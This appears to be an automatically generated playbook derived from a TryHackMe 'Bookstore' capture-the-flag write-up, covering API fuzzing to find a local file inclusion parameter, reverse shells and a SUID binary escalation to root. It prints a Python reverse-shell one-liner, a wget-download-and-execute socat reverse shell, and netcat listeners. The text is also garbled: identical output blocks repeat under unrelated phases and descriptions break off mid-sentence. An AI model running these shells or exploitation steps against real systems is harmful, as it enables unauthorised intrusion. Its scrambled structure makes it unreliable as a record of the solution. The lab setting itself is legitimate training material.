# Bookstore

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5356391EBCFF27B1`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Bookstore/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Bookstore/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Bookstore room, you'll learn: directory enumeration, REST API fuzzing, reversing 64-bit LSB executable, and more! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Bookstore room, you'll learn: directory enumeration, REST API fuzzing, reversing 64-bit LSB executable, and more! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Bookstore and recover the flag.

## Prerequisites

- Install: apt install sqlite3

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Service Enumeration
- HTTP on Port 80
- HTTP on Port 80 (command 2)

## Tools

gobuster, ffuf, dirb, burpsuite, curl, wget, netcat, socat, python, strings, file, ghidra

## Phases

### analysis: Background

A Beginner level box with basic web enumeration and REST API Fuzzing. Difficulty: Medium Overall difficulty for me: Medium Initial foothold: Easy Privilege escalation: Medium

**Expected:** Bookstore is a boot2root CTF machine that teaches a beginner penetration tester basic web enumeration and REST API Fuzzing. Several hints can be found when enumerating the services, the idea is to understand how a vulnerable API can be exploited, you can contact me on twitter @siddhantc_ for giving any feedback regarding the machine.

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 3 ports are opened: Open Ports | Service 22 | OpenSSH 7.6p1 Ubuntu 80 | Apache 2.4.29 ((Ubuntu)) 5000 | Werkzeug 0.14.1 (Python 3.6.9)

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# export RHOSTS={target_ip}

┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# rustscan --ulimit 5000 -t 2000 --range=1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 440e60ab1e865b442851db3f9b122177 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCs5RybjdxaxapwkXwbzqZqONeX4X8rYtfTsy7wey7ZeRNsl36qQWhTrurBWWnYPO7wn2nEQ7Iz0+tmvSI3hms3eIEufCC/2FEftezKhtP1s4/qjp8UmRdaewMW2zYg+UDmn9QYmRfbBH80CLQvBwlsibEi3aLvhi/YrNCzL5yxMFQNWHIEMIry/FK1aSbMj7DEXTRnk5R3CYg3/OX1k3ssy7GlXAcvt5QyfmQQKfwpOG7UM9M8mXDCMiTGlvgx6dJkbG0XI81ho2yMlcDEZ/AsXaDPAKbH+RW5FsC5R1ft9PhRnaIkUoPwCLKl8Tp6YFSPcANVFYwTxtdUReU3QaF9
|   256 592f70769f65abdc0c7dc1a2a34de640 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBCbhAKUo1OeBOX5j9stuJkgBBmhTJ+zWZIRZyNDaSCxG6U817W85c9TV1oWw/A0T

### analysis: HTTP on Port 80

Adding a new domain to /etc/hosts: In the home page, we can see there is a login page: login.html: View-source: Let's enumerate hidden directories via gobuster! /assets/: The js directory sometimes will contain some juicy information: After checking other legit thrid-part JavaScript library, the api.js stood out: /assets/js/api.js: After reading this api.js file, we understand: The API URL is at bookstore.thm:5000 We can get some data at http://bookstore.thm:5000/api/v2/resources/books/random4 i

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# echo "$RHOSTS bookstore.thm" >> /etc/hosts

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# gobuster dir -u http://bookstore.thm/ -w /usr/share/wordlists/dirb/big.txt -t 100 
[...]
/.htpasswd            (Status: 403) [Size: 278]
/.htaccess            (Status: 403) [Size: 278]
/assets               (Status: 301) [Size: 315] [--> http://bookstore.thm/assets/]
/favicon.ico          (Status: 200) [Size: 15406]
/images               (Status: 301) [Size: 315] [--> http://bookstore.thm/images/]
/javascript           (Status: 301) [Size: 319] [--> http://bookstore.thm/javascript/]
/server-status        (Status: 403) [Size: 278]

### analysis: HTTP on Port 80 (command 2)

Adding a new domain to /etc/hosts: In the home page, we can see there is a login page: login.html: View-source: Let's enumerate hidden directories via gobuster! /assets/: The js directory sometimes will contain some juicy information: After checking other legit thrid-part JavaScript library, the api.js stood out: /assets/js/api.js: After reading this api.js file, we understand: The API URL is at bookstore.thm:5000 We can get some data at http://bookstore.thm:5000/api/v2/resources/books/random4 i

Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# gobuster dir -u http://bookstore.thm/ -w /usr/share/wordlists/dirb/big.txt -t 100 
[...]
/.htpasswd            (Status: 403) [Size: 278]
/.htaccess            (Status: 403) [Size: 278]
/assets               (Status: 301) [Size: 315] [--> http://bookstore.thm/assets/]
/favicon.ico          (Status: 200) [Size: 15406]
/images               (Status: 301) [Size: 315] [--> http://bookstore.thm/images/]
/javascript           (Status: 301) [Size: 319] [--> http://bookstore.thm/javascript/]
/server-status        (Status: 403) [Size: 278]

### analysis: HTTP on Port 80 (command 3)

Adding a new domain to /etc/hosts: In the home page, we can see there is a login page: login.html: View-source: Let's enumerate hidden directories via gobuster! /assets/: The js directory sometimes will contain some juicy information: After checking other legit thrid-part JavaScript library, the api.js stood out: /assets/js/api.js: After reading this api.js file, we understand: The API URL is at bookstore.thm:5000 We can get some data at http://bookstore.thm:5000/api/v2/resources/books/random4 i

```js
function getAPIURL() {
var str = window.location.hostname;
str = str + ":5000"
return str;

    }

async function getUsers() {
    var u=getAPIURL();
    let url = 'http://' + u + '/api/v2/resources/books/random4';
    try {
        let res = await fetch(url);
	return await res.json();
    } catch (error) {
        console.log(error);
    }
}

async function renderUsers() {
    let users = await getUsers();
    let html = '';
    users.forEach(user => {
        let htmlSegment = `
	 	        Title : ${user.title} 
                        First Sentence :  
			${user.first_sentence}
                        Author: ${user.author}           
                `;

        html += htmlSegment;
   });
   
    let container = document.getElementById("respons");
    container.innerHTML = html;
}
renderUsers();
//the previous version of the api had a paramter which lead to local file inclusion vulnerability, glad we now have the new version which is secure.
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# gobuster dir -u http://bookstore.thm/ -w /usr/share/wordlists/dirb/big.txt -t 100 
[...]
/.htpasswd            (Status: 403) [Size: 278]
/.htaccess            (Status: 403) [Size: 278]
/assets               (Status: 301) [Size: 315] [--> http://bookstore.thm/assets/]
/favicon.ico          (Status: 200) [Size: 15406]
/images               (Status: 301) [Size: 315] [--> http://bookstore.thm/images/]
/javascript           (Status: 301) [Size: 319] [--> http://bookstore.thm/javascript/]
/server-status        (Status: 403) [Size: 278]

### analysis: HTTP on Port 5000

Home page: gobuster: /console: This is the Werkzeug Debugger console, but it requires a PIN to interact with it... robots.txt /api: API routes:

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# curl http://bookstore.thm:5000/robots.txt
User-agent: *
Disallow: /api

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# gobuster dir -u http://bookstore.thm:5000/ -w /usr/share/wordlists/dirb/big.txt -t 100
[...]
/api                  (Status: 200) [Size: 825]
/console              (Status: 200) [Size: 1985]

### analysis: HTTP on Port 5000 (command 2)

Home page: gobuster: /console: This is the Werkzeug Debugger console, but it requires a PIN to interact with it... robots.txt /api: API routes:

```bash
/api/v2/resources/books/all (Retrieve all books and get the output in a json format)
/api/v2/resources/books/random4 (Retrieve 4 random records)
/api/v2/resources/books?id=1(Search by a specific parameter , id parameter)
/api/v2/resources/books?author=J.K. Rowling (Search by a specific parameter, this query will return all the books with author=J.K. Rowling)
/api/v2/resources/books?published=1993 (This query will return all the books published in the year 1993)
/api/v2/resources/books?author=J.K. Rowling&published=2003 (Search by a combination of 2 or more parameters)
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# gobuster dir -u http://bookstore.thm:5000/ -w /usr/share/wordlists/dirb/big.txt -t 100
[...]
/api                  (Status: 200) [Size: 825]
/console              (Status: 200) [Size: 1985]

### exploitation: Initial Foothold

Armed with the above information, we can start to fuzz the API! Since we see a comment in http://bookstore.thm/assets/js/api.js, which reveals a vulnerability in the previous version, we can try to find the old version of it: Found the old API version: v1 Also, in http://bookstore.thm/assets/js/api.js, it said: the api had a paramter which lead to local file inclusion vulnerability. Let's fuzz the vulnerable GET parameter via ffuf! Hmm... The show GET parameter looks sussy. When we reach to this

Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# ffuf -w /usr/share/seclists/Discovery/Web-Content/common-api-endpoints-mazen160.txt -u http://bookstore.thm:5000/api/FUZZ/resources/books/all -t 100 
[...]
v1                      [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 208ms]
v2                      [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 209ms]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://bookstore.thm:5000/api/v1/resources/books?FUZZ=123 -t 100
[...]
author                  [Status: 200, Size: 3, Words: 1, Lines: 2, Duration: 215ms]
id                      [Status: 200, Size: 3, Words: 1, Lines: 2, Duration: 205ms]
published               [Status: 200, Size: 3, Words: 1, Lines: 2, Duration: 206ms]
show                    [Status: 500, Size: 23076, Words: 3277, Lines: 357, Duration: 214ms]
...
sid:x:1000:1000:Sid,,,:/home/sid:/bin/bash
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# nc -lnvp 443
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOW

### exploitation: Initial Foothold (command 2)

Armed with the above information, we can start to fuzz the API! Since we see a comment in http://bookstore.thm/assets/js/api.js, which reveals a vulnerability in the previous version, we can try to find the old version of it: Found the old API version: v1 Also, in http://bookstore.thm/assets/js/api.js, it said: the api had a paramter which lead to local file inclusion vulnerability. Let's fuzz the vulnerable GET parameter via ffuf! Hmm... The show GET parameter looks sussy. When we reach to this

```py
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# ffuf -w /usr/share/seclists/Discovery/Web-Content/common-api-endpoints-mazen160.txt -u http://bookstore.thm:5000/api/FUZZ/resources/books/all -t 100 
[...]
v1                      [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 208ms]
v2                      [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 209ms]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://bookstore.thm:5000/api/v1/resources/books?FUZZ=123 -t 100
[...]
author                  [Status: 200, Size: 3, Words: 1, Lines: 2, Duration: 215ms]
id                      [Status: 200, Size: 3, Words: 1, Lines: 2, Duration: 205ms]
published               [Status: 200, Size: 3, Words: 1, Lines: 2, Duration: 206ms]
show                    [Status: 500, Size: 23076, Words: 3277, Lines: 357, Duration: 214ms]
...
sid:x:1000:1000:Sid,,,:/home/sid:/bin/bash
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# nc -lnvp 443
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOW

### exploitation: Initial Foothold (command 3)

Armed with the above information, we can start to fuzz the API! Since we see a comment in http://bookstore.thm/assets/js/api.js, which reveals a vulnerability in the previous version, we can try to find the old version of it: Found the old API version: v1 Also, in http://bookstore.thm/assets/js/api.js, it said: the api had a paramter which lead to local file inclusion vulnerability. Let's fuzz the vulnerable GET parameter via ffuf! Hmm... The show GET parameter looks sussy. When we reach to this

Documented artifact:
┌──(root🌸siunam)-[/opt/static-binaries/binaries/linux/x86_64]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

sid@bookstore:~$ wget http://{target_ip}/socat -O /tmp/socat;chmod +x /tmp/socat;/tmp/socat TCP:{target_ip}:4444 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane

┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4444
2022/10/22 03:28:20 socat[38546] N opening character device "/dev/pts/2" for reading and writing
2022/10/22 03:28:20 socat[38546] N listening on AF=2 0.0.0.0:4444
                                                                 2022/10/22 03:28:34 socat[38546] N accepting connection from AF=2 {target_ip}:42772 on AF=2 {target_ip}:4444
                                                                   2022/10/22 03:28:34 socat[38546] N starting data transfer loop with FDs [5,5] and [7,7]
                                               sid@bookstore:~$ 
sid@bookstor

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# ffuf -w /usr/share/seclists/Discovery/Web-Content/common-api-endpoints-mazen160.txt -u http://bookstore.thm:5000/api/FUZZ/resources/books/all -t 100 
[...]
v1                      [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 208ms]
v2                      [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 209ms]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://bookstore.thm:5000/api/v1/resources/books?FUZZ=123 -t 100
[...]
author                  [Status: 200, Size: 3, Words: 1, Lines: 2, Duration: 215ms]
id                      [Status: 200, Size: 3, Words: 1, Lines: 2, Duration: 205ms]
published               [Status: 200, Size: 3, Words: 1, Lines: 2, Duration: 206ms]
show                    [Status: 500, Size: 23076, Words: 3277, Lines: 357, Duration: 214ms]
...
sid:x:1000:1000:Sid,,,:/home/sid:/bin/bash
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# nc -lnvp 443
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOW

### analysis: sid to root

In user sid home directory, we have something interesting: Let's look at the books.db first! We can open it via sqlite3! Nevermind, let's transfer this SQLite database file to our attacker machine! Enumerate the books.db database: Found table: books Found columns: id, published, author, title, first_sentence. Hmm... Nothing interesting, I thought it has some credentails in there. How about the try-harder file? It's an 64-bit LSB executable, has SUID sticky bit, and it's owned by root! Which we c

Documented artifact:
sid@bookstore:~$ sqlite3 books.db 

Command 'sqlite3' not found, but can be installed with:

apt install sqlite3
Please ask your administrator.

**Expected:** sid@bookstore:~$ ls -lah
[...]
-rw-rw-r-- 1 sid  sid   16K Oct 19  2020 books.db
[...]
-rwsrwsr-x 1 root sid  8.3K Oct 20  2020 try-harder
[...]
...
sid@bookstore:~$ file books.db 
books.db: SQLite 3.x database, last written using SQLite version 3033000
...
sid@bookstore:~$ strings try-harder
[...]
AWAVI
AUATL
[]A\A]A^A_
What's The Magic Number?!
/bin/bash -p
Incorrect Try Harder
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# ghidra
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# python3 try-harder.py
{Redacted}
...
sid@bookstore:~$ ./try-harder 
What's The Magic Number?!
{Redacted}

root@bookstore:~# whoami;hostname;id;ip a
root
bookstore
uid=0(root) gid=1000(sid) groups=1000(sid)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:5f:3c:06:69:8b brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 3153sec preferred_lft 3153sec
    inet6 fe80::5f:3cff:fe06:698b/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: sid to root (command 2)

In user sid home directory, we have something interesting: Let's look at the books.db first! We can open it via sqlite3! Nevermind, let's transfer this SQLite database file to our attacker machine! Enumerate the books.db database: Found table: books Found columns: id, published, author, title, first_sentence. Hmm... Nothing interesting, I thought it has some credentails in there. How about the try-harder file? It's an 64-bit LSB executable, has SUID sticky bit, and it's owned by root! Which we c

Documented artifact:
sid@bookstore:~$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...

┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# wget http://$RHOSTS:8000/books.db

**Expected:** sid@bookstore:~$ ls -lah
[...]
-rw-rw-r-- 1 sid  sid   16K Oct 19  2020 books.db
[...]
-rwsrwsr-x 1 root sid  8.3K Oct 20  2020 try-harder
[...]
...
sid@bookstore:~$ file books.db 
books.db: SQLite 3.x database, last written using SQLite version 3033000
...
sid@bookstore:~$ strings try-harder
[...]
AWAVI
AUATL
[]A\A]A^A_
What's The Magic Number?!
/bin/bash -p
Incorrect Try Harder
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# ghidra
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore]
└─# python3 try-harder.py
{Redacted}
...
sid@bookstore:~$ ./try-harder 
What's The Magic Number?!
{Redacted}

root@bookstore:~# whoami;hostname;id;ip a
root
bookstore
uid=0(root) gid=1000(sid) groups=1000(sid)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:5f:3c:06:69:8b brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 3153sec preferred_lft 3153sec
    inet6 fe80::5f:3cff:fe06:698b/64 scope link 
       valid_lft forever preferred_lft forever

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Bookstore/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Bookstore/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
